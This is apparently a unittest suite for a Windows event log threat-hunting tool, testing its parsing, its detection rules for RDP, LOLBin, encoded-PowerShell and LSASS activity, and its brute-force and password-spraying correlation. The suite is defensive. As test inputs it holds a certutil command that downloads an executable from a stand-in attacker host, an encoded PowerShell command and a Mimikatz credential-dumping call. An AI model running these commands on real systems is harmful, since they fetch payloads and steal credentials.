#!/usr/bin/env python3
"""Tests for windows_event_log_threat_hunter.py (stdlib unittest only).

Run:  python3 tests/run_tests.py
"""

import json
import os
import sys
import unittest
from datetime import datetime

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, ROOT)

import windows_event_log_threat_hunter as hunter  # noqa: E402


def ev(index, event_id, **kwargs):
    """Build a minimal Event for rule tests."""
    data = {"EventID": event_id}
    data.update(kwargs)
    return hunter.normalise_event(index, data)


def event_list(*specs):
    return [ev(i + 1, spec[0], **spec[1]) for i, spec in enumerate(specs)]


class TestParsing(unittest.TestCase):
    def test_jsonl_parsing(self):
        text = ('{"EventID": 4624, "TimeCreated": "2026-11-28T09:00:00",'
                ' "TargetUserName": "sara"}\n'
                '{"EventID": 4625, "TimeCreated": "2026-11-28T09:01:00"}\n')
        events = hunter.load_events(text, "jsonl")
        self.assertEqual(len(events), 2)
        self.assertEqual(events[0].event_id, 4624)
        self.assertEqual(events[0].account, "sara")
        self.assertEqual(events[0].time, datetime(2026, 11, 28, 9, 0, 0))

    def test_csv_parsing(self):
        text = ("EventID,TimeCreated,TargetUserName,LogonType\n"
                "4624,2026-11-28 09:00:00,sara,2\n")
        events = hunter.load_events(text, "csv")
        self.assertEqual(len(events), 1)
        self.assertEqual(events[0].event_id, 4624)
        self.assertEqual(events[0].logon_type, "2")

    def test_auto_format_detection(self):
        self.assertEqual(len(hunter.load_events('{"EventID": 4624}\n', "auto")), 1)
        self.assertEqual(len(hunter.load_events("EventID\n4624\n", "auto")), 1)

    def test_bad_json_raises(self):
        with self.assertRaises(ValueError):
            hunter.load_events("{not json}\n", "jsonl")

    def test_case_insensitive_keys(self):
        event = hunter.normalise_event(1, {"eventid": 4624,
                                            "targetusername": "sara"})
        self.assertEqual(event.event_id, 4624)
        self.assertEqual(event.account, "sara")

    def test_unparsable_time_is_none(self):
        event = hunter.normalise_event(1, {"EventID": 4624,
                                            "TimeCreated": "sometime"})
        self.assertIsNone(event.time)

    def test_member_name_preferred_for_group_adds(self):
        event = ev(1, 4732, TargetUserName="administrator",
                   MemberName="svc_backup", TargetGroupName="Domain Admins")
        finding = hunter.rule_added_to_privileged_group(event)
        self.assertIsNotNone(finding)
        self.assertIn("svc_backup", finding.explanation)


class TestPerEventRules(unittest.TestCase):
    def test_rdp_logon_external_is_high(self):
        finding = hunter.rule_rdp_logon(
            ev(1, 4624, TargetUserName="admin", LogonType="10",
               SourceNetworkAddress="45.1.2.3"))
        self.assertIsNotNone(finding)
        self.assertEqual(finding.severity, "high")
        self.assertEqual(finding.mitre, "T1021.001")

    def test_rdp_logon_internal_is_medium(self):
        finding = hunter.rule_rdp_logon(
            ev(1, 4624, TargetUserName="admin", LogonType="10",
               SourceNetworkAddress="192.168.1.10"))
        self.assertEqual(finding.severity, "medium")

    def test_non_rdp_logon_is_quiet(self):
        self.assertIsNone(hunter.rule_rdp_logon(
            ev(1, 4624, TargetUserName="admin", LogonType="2")))

    def test_log_cleared(self):
        finding = hunter.rule_log_cleared(ev(1, 1102, Channel="Security"))
        self.assertEqual(finding.severity, "high")
        self.assertEqual(finding.mitre, "T1070.001")

    def test_office_spawned_shell(self):
        finding = hunter.rule_office_spawned_shell(
            ev(1, 4688, NewProcessName="powershell.exe",
               CreatorProcessName="C:\\Office\\WINWORD.EXE"))
        self.assertEqual(finding.severity, "high")

    def test_office_spawned_browser_is_quiet(self):
        self.assertIsNone(hunter.rule_office_spawned_shell(
            ev(1, 4688, NewProcessName="chrome.exe",
               CreatorProcessName="C:\\Office\\WINWORD.EXE")))

    def test_lolbin_certutil_download(self):
        finding = hunter.rule_lolbin_execution(
            ev(1, 4688, NewProcessName="certutil.exe",
               CommandLine="certutil -urlcache -f http://evil.example/x.exe"))
        self.assertEqual(finding.severity, "high")

    def test_plain_notepad_is_quiet(self):
        self.assertIsNone(hunter.rule_lolbin_execution(
            ev(1, 4688, NewProcessName="notepad.exe")))

    def test_encoded_powershell(self):
        finding = hunter.rule_encoded_powershell(
            ev(1, 4688, CommandLine="powershell -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQ=="))
        self.assertEqual(finding.severity, "high")

    def test_plain_powershell_is_quiet(self):
        self.assertIsNone(hunter.rule_encoded_powershell(
            ev(1, 4688, CommandLine="powershell.exe Get-Process")))

    def test_credential_keywords(self):
        finding = hunter.rule_credential_keywords(
            ev(1, 4104, ScriptBlockText="Invoke-Mimikatz -DumpCreds"))
        self.assertEqual(finding.mitre, "T1003.001")

    def test_lsass_access(self):
        finding = hunter.rule_lsass_access(
            ev(1, 4663, ProcessName="mimi.exe", ObjectName="LSASS"))
        self.assertEqual(finding.severity, "high")

    def test_non_lsass_object_is_quiet(self):
        self.assertIsNone(hunter.rule_lsass_access(
            ev(1, 4663, ProcessName="notepad.exe", ObjectName="notepad.txt")))

    def test_service_from_public_folder_is_high(self):
        finding = hunter.rule_service_installed(
            ev(1, 7045, ServiceName="Helper",
               ServiceFileName="C:\\Users\\Public\\helper.exe"))
        self.assertEqual(finding.severity, "high")

    def test_service_from_system32_is_medium(self):
        finding = hunter.rule_service_installed(
            ev(1, 7045, ServiceName="Spooler",
               ServiceFileName="C:\\Windows\\System32\\spoolsv.exe"))
        self.assertEqual(finding.severity, "medium")

    def test_off_hours_logon(self):
        finding = hunter.rule_off_hours_logon(
            ev(1, 4624, TargetUserName="admin", LogonType="2",
               TimeCreated="2026-11-27T03:12:00"))  # a Friday
        self.assertEqual(finding.severity, "low")

    def test_business_hours_logon_is_quiet(self):
        self.assertIsNone(hunter.rule_off_hours_logon(
            ev(1, 4624, TargetUserName="admin", LogonType="2",
               TimeCreated="2026-11-27T10:00:00")))

    def test_non_privileged_group_add_is_quiet(self):
        self.assertIsNone(hunter.rule_added_to_privileged_group(
            ev(1, 4732, MemberName="sara", TargetGroupName="Marketing")))


class TestCorrelation(unittest.TestCase):
    def _failures(self, count, start_minute=0):
        specs = []
        for i in range(count):
            specs.append((4625, {"TargetUserName": "administrator",
                                 "LogonType": "3",
                                 "SourceNetworkAddress": "45.1.2.3",
                                 "TimeCreated": f"2026-11-28T08:0{start_minute + i}:00"}))
        return event_list(*specs)

    def test_brute_force_fires_at_five(self):
        findings = hunter.rule_brute_force(self._failures(5))
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].severity, "high")

    def test_four_failures_are_quiet(self):
        self.assertEqual(hunter.rule_brute_force(self._failures(4)), [])

    def test_success_after_brute_force(self):
        events = self._failures(5) + [ev(6, 4624, TargetUserName="administrator",
                                         LogonType="3",
                                         SourceNetworkAddress="45.1.2.3",
                                         TimeCreated="2026-11-28T08:06:00")]
        findings = hunter.rule_success_after_brute_force(events)
        self.assertEqual(len(findings), 1)
        self.assertIn("guessed", findings[0].title.lower())

    def test_password_spraying(self):
        specs = []
        for i in range(10):
            specs.append((4625, {"TargetUserName": f"user{i}",
                                 "LogonType": "3",
                                 "SourceNetworkAddress": "45.1.2.3",
                                 "TimeCreated": "2026-11-28T08:00:00"}))
        findings = hunter.rule_repeated_failures_different_accounts(
            event_list(*specs))
        self.assertEqual(len(findings), 1)
        self.assertEqual(findings[0].rule_id, "PASSWORD-SPRAYING")


class TestScoringAndOutput(unittest.TestCase):
    def test_clean_log_scores_100(self):
        events = hunter.load_events(
            open(os.path.join(ROOT, "examples",
                              "sample-clean-events.jsonl"),
                 encoding="utf-8").read(), "jsonl")
        report = hunter.analyse(events)
        self.assertEqual(report.score, 100)
        self.assertEqual(report.grade, "A")
        self.assertEqual(report.findings, [])

    def test_attack_log_scores_zero_grade_f(self):
        events = hunter.load_events(
            open(os.path.join(ROOT, "examples",
                              "sample-attack-events.jsonl"),
                 encoding="utf-8").read(), "jsonl")
        report = hunter.analyse(events)
        self.assertEqual(report.score, 0)
        self.assertEqual(report.grade, "F")
        self.assertEqual(len(report.findings), 17)
        self.assertEqual(report.severities["high"], 10)
        self.assertEqual(report.severities["medium"], 6)
        self.assertEqual(report.severities["low"], 1)

    def test_min_severity_filter(self):
        events = hunter.load_events(
            open(os.path.join(ROOT, "examples",
                              "sample-attack-events.jsonl"),
                 encoding="utf-8").read(), "jsonl")
        report = hunter.analyse(events, min_severity="high")
        self.assertTrue(all(f.severity == "high" for f in report.findings))
        self.assertEqual(len(report.findings), 10)

    def test_grade_boundaries(self):
        self.assertEqual(hunter.grade_for(95), "A")
        self.assertEqual(hunter.grade_for(85), "B")
        self.assertEqual(hunter.grade_for(75), "C")
        self.assertEqual(hunter.grade_for(55), "D")
        self.assertEqual(hunter.grade_for(20), "F")

    def test_json_output_is_valid(self):
        events = hunter.load_events(
            open(os.path.join(ROOT, "examples",
                              "sample-attack-events.jsonl"),
                 encoding="utf-8").read(), "jsonl")
        report = hunter.analyse(events)
        data = json.loads(json.dumps(report.to_dict()))
        self.assertEqual(data["score"], 0)
        self.assertEqual(len(data["findings"]), 17)

    def test_csv_output_has_header_and_rows(self):
        events = hunter.load_events(
            open(os.path.join(ROOT, "examples",
                              "sample-attack-events.jsonl"),
                 encoding="utf-8").read(), "jsonl")
        report = hunter.analyse(events)
        rows = hunter.render_csv(report).strip().splitlines()
        self.assertEqual(len(rows), 18)  # header + 17 findings
        self.assertTrue(rows[0].startswith("rule_id"))

    def test_main_exit_codes(self):
        attack = os.path.join(ROOT, "examples", "sample-attack-events.jsonl")
        clean = os.path.join(ROOT, "examples", "sample-clean-events.jsonl")
        self.assertEqual(hunter.main([attack]), 0)
        self.assertEqual(hunter.main([attack, "--fail-on", "high"]), 1)
        self.assertEqual(hunter.main([clean, "--fail-on", "high"]), 0)
        self.assertEqual(hunter.main(["/does/not/exist.jsonl"]), 2)
        self.assertEqual(hunter.main([clean, "--json"]), 0)


if __name__ == "__main__":
    unittest.main(verbosity=2)
